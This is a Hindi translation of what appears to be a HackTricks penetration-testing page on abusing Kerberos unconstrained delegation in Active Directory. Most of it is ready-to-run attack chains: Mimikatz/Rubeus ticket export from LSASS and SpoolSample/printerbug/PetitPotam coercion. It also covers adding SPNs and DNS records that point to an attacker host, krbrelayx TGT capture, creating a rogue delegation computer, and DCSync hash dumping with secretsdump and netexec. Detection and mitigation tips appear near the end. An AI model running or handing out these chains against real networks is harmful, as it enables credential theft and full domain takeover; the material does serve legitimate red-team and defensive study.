# <span class="translation-source-anchor" id="unconstrained-delegation"></span>अप्रतिबंधित डेलिगेशन

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="unconstrained-delegation-1"></span>अप्रतिबंधित डेलिगेशन

यह एक ऐसी सुविधा है जिसे डोमेन एडमिनिस्ट्रेटर डोमेन के किसी भी **कंप्यूटर** पर सेट कर सकता है। फिर, जब भी कोई **उपयोगकर्ता लॉग इन करता है** , तो उस उपयोगकर्ता के **TGT की एक प्रति** DC द्वारा दिए गए TGS के अंदर **भेजी जाती है** और **LSASS में मेमोरी में सहेजी जाती है**। इसलिए, यदि आपके पास उस मशीन पर एडमिनिस्ट्रेटर विशेषाधिकार हैं, तो आप किसी भी मशीन पर **टिकट डंप करके उपयोगकर्ताओं का रूप धारण कर सकेंगे**।

इसलिए यदि कोई डोमेन एडमिन “अप्रतिबंधित डेलिगेशन” सुविधा सक्रिय वाले कंप्यूटर पर लॉग इन करता है, और आपके पास उस मशीन पर स्थानीय एडमिन विशेषाधिकार हैं, तो आप टिकट डंप करके कहीं भी डोमेन एडमिन का रूप धारण कर सकेंगे (डोमेन प्रिविलेज एस्केलेशन)।

आप **इस एट्रिब्यूट वाले कंप्यूटर ऑब्जेक्ट खोज सकते हैं** और जाँच सकते हैं कि [userAccountControl](<https://msdn.microsoft.com/en-us/library/ms680832(v=vs.85).aspx>) एट्रिब्यूट में [ADS_UF_TRUSTED_FOR_DELEGATION](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) शामिल है या नहीं। आप यह काम LDAP फ़िल्टर ‘(userAccountControl:1.2.840.113556.1.4.803:=524288)’ से कर सकते हैं, जैसा कि powerview करता है:

```bash
# List unconstrained computers
## Powerview
## A DCs always appear and might be useful to attack a DC from another compromised DC from a different domain (coercing the other DC to authenticate to it)
Get-DomainComputer –Unconstrained –Properties name
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)'

## ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=524288))" --attributes samaccountname,dnshostname,operatingsystem

# Export tickets with Mimikatz
## Access LSASS memory
privilege::debug
sekurlsa::tickets /export #Recommended way
kerberos::list /export #Another way

# Monitor logins and export new tickets
## Doens't access LSASS memory directly, but uses Windows APIs
Rubeus.exe dump
Rubeus.exe monitor /interval:10 [/filteruser:<username>] #Check every 10s for new TGTs
```

**Mimikatz** या **Rubeus for a** [**Pass the Ticket**](pass-the-ticket.md) के साथ Administrator (या पीड़ित उपयोगकर्ता) का टिकट मेमोरी में लोड करें।\
अधिक जानकारी: [https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)<sup>[[2]](#references)</sup>\
[**ired.team पर अप्रतिबंधित डेलिगेशन के बारे में अधिक जानकारी।**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="force-authentication"></span>**प्रमाणीकरण के लिए बाध्य करना**

यदि कोई हमलावर **“अप्रतिबंधित डेलिगेशन” के लिए अनुमत कंप्यूटर को हैक करने में सक्षम है**, तो वह सर्वर की मेमोरी में TGT **सहेजते हुए** , किसी **प्रिंट सर्वर** को उसके विरुद्ध **स्वचालित रूप से लॉग इन** करने के लिए **बहला** सकता है।\
फिर, हमलावर उपयोगकर्ता प्रिंट सर्वर कंप्यूटर खाते का रूप धारण करने के लिए **Pass the Ticket हमला** कर सकता है।

प्रिंट सर्वर को किसी भी मशीन पर लॉग इन करवाने के लिए आप [**SpoolSample**](https://github.com/leechristensen/SpoolSample) का उपयोग कर सकते हैं:

```bash
.\SpoolSample.exe <printmachine> <unconstrinedmachine>
```

यदि TGT डोमेन कंट्रोलर का है, तो आप [**DCSync हमला**](acl-persistence-abuse/index.html#dcsync) कर सकते हैं और DC से सभी हैश प्राप्त कर सकते हैं।\
[**इस हमले के बारे में ired.team पर अधिक जानकारी।**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)<sup>[[10]](#references)</sup>

प्रमाणीकरण के लिए **बाध्य करने** के अन्य तरीके यहाँ देखें:


{{#ref}}
printers-spooler-service-abuse.md
{{#endref}}

पीड़ित को आपके अप्रतिबंधित-डेलिगेशन होस्ट पर **Kerberos** के ज़रिए प्रमाणित करवाने वाला कोई भी अन्य कोअर्शन प्रिमिटिव भी काम करता है। आधुनिक परिवेशों में, इसका अक्सर मतलब होता है कि क्लासिक PrinterBug फ़्लो की जगह **PetitPotam**, **DFSCoerce**, **ShadowCoerce**, **MS-EVEN** या **WebClient/WebDAV**-आधारित कोअर्शन का उपयोग करना—यह इस पर निर्भर करता है कि कौन-सा RPC इंटरफ़ेस उपलब्ध है।

### <span class="translation-source-anchor" id="abusing-a-userservice-account-with-unconstrained-delegation"></span>अप्रतिबंधित डेलिगेशन वाले उपयोगकर्ता/सेवा खाते का दुरुपयोग

अप्रतिबंधित डेलिगेशन **केवल कंप्यूटर ऑब्जेक्ट तक सीमित नहीं है**। किसी **उपयोगकर्ता/सेवा खाते** को भी `TRUSTED_FOR_DELEGATION` के रूप में कॉन्फ़िगर किया जा सकता है। इस स्थिति में, व्यावहारिक आवश्यकता यह है कि खाते को उसके स्वामित्व वाले **SPN** के लिए Kerberos सेवा टिकट प्राप्त हों।

इससे हमले के 2 बहुत आम तरीके सामने आते हैं:

1. आप बिना प्रतिबंधित डेलीगेशन वाले **उपयोगकर्ता खाते** का पासवर्ड/हैश हासिल करते हैं, फिर उसी खाते में **SPN जोड़ते हैं**।
2. खाते में पहले से एक या अधिक SPN हैं, लेकिन उनमें से एक **पुराने/सेवा से हटाए गए होस्टनाम** की ओर संकेत करता है; गुम **DNS A रिकॉर्ड** को फिर से बनाना, SPN सेट में बदलाव किए बिना, प्रमाणीकरण प्रवाह को हाइजैक करने के लिए पर्याप्त है।<sup>[[8]](#references)</sup>

Linux पर न्यूनतम प्रक्रिया:

```bash
# 1) Find unconstrained-delegation users and their SPNs
Get-DomainUser -LdapFilter '(userAccountControl:1.2.840.113556.1.4.803:=524288)' -Properties serviceprincipalname | ? {$_.serviceprincipalname}
findDelegation.py -target-domain <DOMAIN_FQDN> <DOMAIN>/<USER>:'<PASS>'

# 2) If needed, add a listener SPN to the compromised unconstrained user
python3 addspn.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -s 'HOST/kud-listener.<DOMAIN_FQDN>' --target-type samname <DC_IP>

# 3) Make the hostname resolve to your attacker box
python3 dnstool.py -u '<DOMAIN>\\svc_kud' -p '<PASS>' \
  -r 'kud-listener.<DOMAIN_FQDN>' -a add -t A -d <ATTACKER_IP> <DC_IP>

# 4) Start krbrelayx with the unconstrained user's Kerberos material
#    For user accounts, the salt is usually UPPERCASE_REALM + samAccountName
python3 krbrelayx.py --krbsalt '<DOMAIN_FQDN_UPPERCASE>svc_kud' --krbpass '<PASS>' -dc-ip <DC_IP>

# 5) Coerce the DC/target server to authenticate to the SPN you own
python3 printerbug.py '<DOMAIN>/svc_kud:<PASS>'@<DC_FQDN> kud-listener.<DOMAIN_FQDN>
# Or swap the coercion primitive for PetitPotam / DFSCoerce / Coercer if needed

# 6) Reuse the captured ccache for DCSync or lateral movement
KRB5CCNAME=DC1\\$@<DOMAIN_FQDN>_krbtgt@<DOMAIN_FQDN>.ccache \
  secretsdump.py -k -no-pass -just-dc <DOMAIN_FQDN>/ -dc-ip <DC_IP>
```

Notes:

- यह खास तौर पर तब उपयोगी है जब बिना प्रतिबंधित डेलीगेशन वाला प्रिंसिपल **सेवा खाता** हो और आपके पास केवल उसके क्रेडेंशियल हों, डोमेन से जुड़े होस्ट पर कोड निष्पादन की सुविधा न हो।
- अगर लक्ष्य उपयोगकर्ता के पास पहले से कोई **पुराना SPN** है, तो संबंधित **DNS रिकॉर्ड** को फिर से बनाना AD में नया SPN लिखने की तुलना में कम शोरगुल वाला हो सकता है।
- हाल की Linux-केंद्रित तकनीकों में `addspn.py`, `dnstool.py`, `krbrelayx.py` और प्रमाणीकरण के लिए बाध्य करने वाला एक तरीका इस्तेमाल होता है; इस पूरी शृंखला को पूरा करने के लिए आपको Windows होस्ट को छूने की ज़रूरत नहीं है।

### <span class="translation-source-anchor" id="abusing-unconstrained-delegation-with-an-attacker-created-computer"></span>हमलावर द्वारा बनाए गए कंप्यूटर से बिना प्रतिबंधित डेलीगेशन का दुरुपयोग

आधुनिक डोमेन में अक्सर `MachineAccountQuota > 0` (डिफ़ॉल्ट 10) सक्षम होता है, जिससे कोई भी प्रमाणित प्रिंसिपल अधिकतम N कंप्यूटर ऑब्जेक्ट बना सकता है। अगर आपके पास `SeEnableDelegationPrivilege` टोकन विशेषाधिकार (या समकक्ष अधिकार) भी हैं, तो आप नए बनाए गए कंप्यूटर को बिना प्रतिबंधित डेलीगेशन के लिए विश्वसनीय के रूप में सेट कर सकते हैं और विशेषाधिकार-युक्त सिस्टम से आने वाले TGT हासिल कर सकते हैं।<sup>[[1]](#references)</sup>

उच्च-स्तरीय प्रवाह:

1) अपने नियंत्रण में एक कंप्यूटर बनाएँ

```bash
# Impacket addcomputer.py (any authenticated user if MachineAccountQuota > 0)
addcomputer.py -computer-name <FAKEHOST> -computer-pass '<Strong.Passw0rd>' -dc-ip <DC_IP> <DOMAIN>/<USER>:'<PASS>'
```

2) डोमेन के भीतर नकली होस्टनाम को रिज़ॉल्व होने योग्य बनाएँ

```bash
# krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP
python3 dnstool.py -u '<DOMAIN>\\<FAKEHOST>$' -p '<Strong.Passw0rd>' \
  --action add --record <FAKEHOST>.<DOMAIN_FQDN> --type A --data <ATTACKER_IP> \
  -dns-ip <DC_IP> <DC_FQDN>
```

3) हमलावर के नियंत्रण वाले कंप्यूटर पर बिना प्रतिबंधित डेलीगेशन सक्षम करें

```bash
# Requires SeEnableDelegationPrivilege (commonly held by domain admins or delegated admins)
# BloodyAD example
bloodyAD -d <DOMAIN_FQDN> -u <USER> -p '<PASS>' --host <DC_FQDN> add uac '<FAKEHOST>$' -f TRUSTED_FOR_DELEGATION
```

यह क्यों काम करता है: बिना प्रतिबंधित डेलीगेशन में, डेलीगेशन-सक्षम कंप्यूटर का LSA आने वाले TGT को कैश करता है। अगर आप किसी DC या विशेषाधिकार-युक्त सर्वर को अपने नकली होस्ट से प्रमाणीकरण करने के लिए छलते हैं, तो उसका मशीन TGT संग्रहीत हो जाएगा और उसे निर्यात किया जा सकेगा।

4) निर्यात मोड में krbrelayx शुरू करें और Kerberos सामग्री तैयार करें

```bash
# Older labs often use RC4/NT hashes, but modern domains frequently negotiate AES for machine accounts.
# Prefer supplying the AES key directly, or derive it from the known password+salt if needed.
python3 krbrelayx.py --aesKey <AES256_KEY> -dc-ip <DC_IP>

# Alternative if you know the password and correct Kerberos salt:
python3 krbrelayx.py --krbpass '<Strong.Passw0rd>' --krbsalt '<CASE_SENSITIVE_SALT>' -dc-ip <DC_IP>
```

5) DC/सर्वर से अपने नकली होस्ट पर प्रमाणीकरण करवाएँ

```bash
# netexec (CME fork) coerce_plus module supports multiple coercion vectors
# Common options: METHOD=PrinterBug|PetitPotam|DFSCoerce|MSEven
netexec smb <DC_FQDN> -u '<FAKEHOST>$' -p '<Strong.Passw0rd>' -M coerce_plus -o LISTENER=<FAKEHOST>.<DOMAIN_FQDN> METHOD=PrinterBug
```

जब कोई मशीन प्रमाणीकरण करती है, तो krbrelayx ccache फ़ाइलें सहेजेगा, उदाहरण के लिए:

```
Got ticket for DC1$@DOMAIN.TLD [krbtgt@DOMAIN.TLD]
Saving ticket in DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache
```

6) DCSync करने के लिए पकड़े गए DC मशीन TGT का उपयोग करें

```bash
# Create a krb5.conf for the realm (netexec helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# Use the saved ccache to DCSync (netexec helper)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Alternatively with Impacket (Kerberos from ccache)
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

टिप्पणियाँ और आवश्यकताएँ:

- `MachineAccountQuota > 0` गैर-विशेषाधिकार प्राप्त उपयोगकर्ताओं द्वारा कंप्यूटर बनाने की सुविधा सक्षम करता है; अन्यथा आपको स्पष्ट अधिकारों की आवश्यकता होगी।
- कंप्यूटर पर `TRUSTED_FOR_DELEGATION` सेट करने के लिए `SeEnableDelegationPrivilege` (या डोमेन एडमिन अधिकार) आवश्यक हैं।
- अपने नकली होस्ट के लिए नाम रिज़ॉल्यूशन (DNS A रिकॉर्ड) सुनिश्चित करें, ताकि DC FQDN के ज़रिए उस तक पहुँच सके।
- प्रमाणीकरण करवाने के लिए एक उपयुक्त तरीका आवश्यक है (PrinterBug/MS-RPRN, EFSRPC/PetitPotam, DFSCoerce, MS-EVEN आदि)। हो सके तो DC पर इन्हें अक्षम करें।
- यदि पीड़ित खाता **"खाता संवेदनशील है और इसे प्रत्यायोजित नहीं किया जा सकता"** के रूप में चिह्नित है या **Protected Users** का सदस्य है, तो अग्रेषित TGT सेवा टिकट में शामिल नहीं होगा, इसलिए इस श्रृंखला से पुनः उपयोग योग्य TGT प्राप्त नहीं होगा।<sup>[[9]](#references)</sup>
- यदि प्रमाणीकरण करने वाले क्लाइंट/सर्वर पर **Credential Guard** सक्षम है, तो Windows **Kerberos unconstrained delegation** को अवरुद्ध करता है, जिससे ऑपरेटर के दृष्टिकोण से अन्यथा मान्य coercion पथ विफल हो सकते हैं।

पहचान और सुरक्षा मज़बूत करने के सुझाव:

- जब UAC में `TRUSTED_FOR_DELEGATION` सेट हो, तो इवेंट ID 4741 (कंप्यूटर खाता बनाया गया) और 4742/4738 (कंप्यूटर/उपयोगकर्ता खाता बदला गया) पर अलर्ट दें।
- डोमेन ज़ोन में असामान्य DNS A-record जोड़ने की निगरानी करें।
- अप्रत्याशित होस्ट से 4768/4769 की संख्या में उछाल और गैर-DC होस्ट पर DC-प्रमाणीकरण पर नज़र रखें।
- `SeEnableDelegationPrivilege` को न्यूनतम आवश्यक लोगों तक सीमित रखें, जहाँ संभव हो `MachineAccountQuota=0` सेट करें और DC पर Print Spooler को अक्षम करें। LDAP signing और channel binding लागू करें।

### <span class="translation-source-anchor" id="mitigation"></span>बचाव

- DA/Admin लॉगिन को विशिष्ट सेवाओं तक सीमित रखें
- विशेषाधिकार प्राप्त खातों के लिए "खाता संवेदनशील है और इसे प्रत्यायोजित नहीं किया जा सकता" सेट करें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [HTB: Delegate — SYSVOL क्रेडेंशियल → लक्षित Kerberoast → Unconstrained Delegation → DA तक DCSync](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)
- [2] [harmj0y – S4U2Pwnage](https://www.harmj0y.net/blog/activedirectory/s4u2pwnage/)
- [3] [ired.team – अप्रतिबंधित delegation के ज़रिए डोमेन का समझौता](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-unrestricted-kerberos-delegation)
- [4] [krbrelayx](https://github.com/dirkjanm/krbrelayx)
- [5] [Impacket addcomputer.py](https://github.com/fortra/impacket)
- [6] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [7] [netexec (CME का फ़ोर्क)](https://github.com/Pennyw0rth/NetExec)
- [8] [Praetorian – Active Directory में Unconstrained Delegation](https://www.praetorian.com/blog/unconstrained-delegation-active-directory/)
- [9] [Microsoft Learn – Protected Users सुरक्षा समूह](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
- [10] [ired.team – DC print server और Kerberos delegation के ज़रिए डोमेन का समझौता](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/domain-compromise-via-dc-print-server-and-kerberos-delegation)

{{#include ../../banners/hacktricks-training.md}}
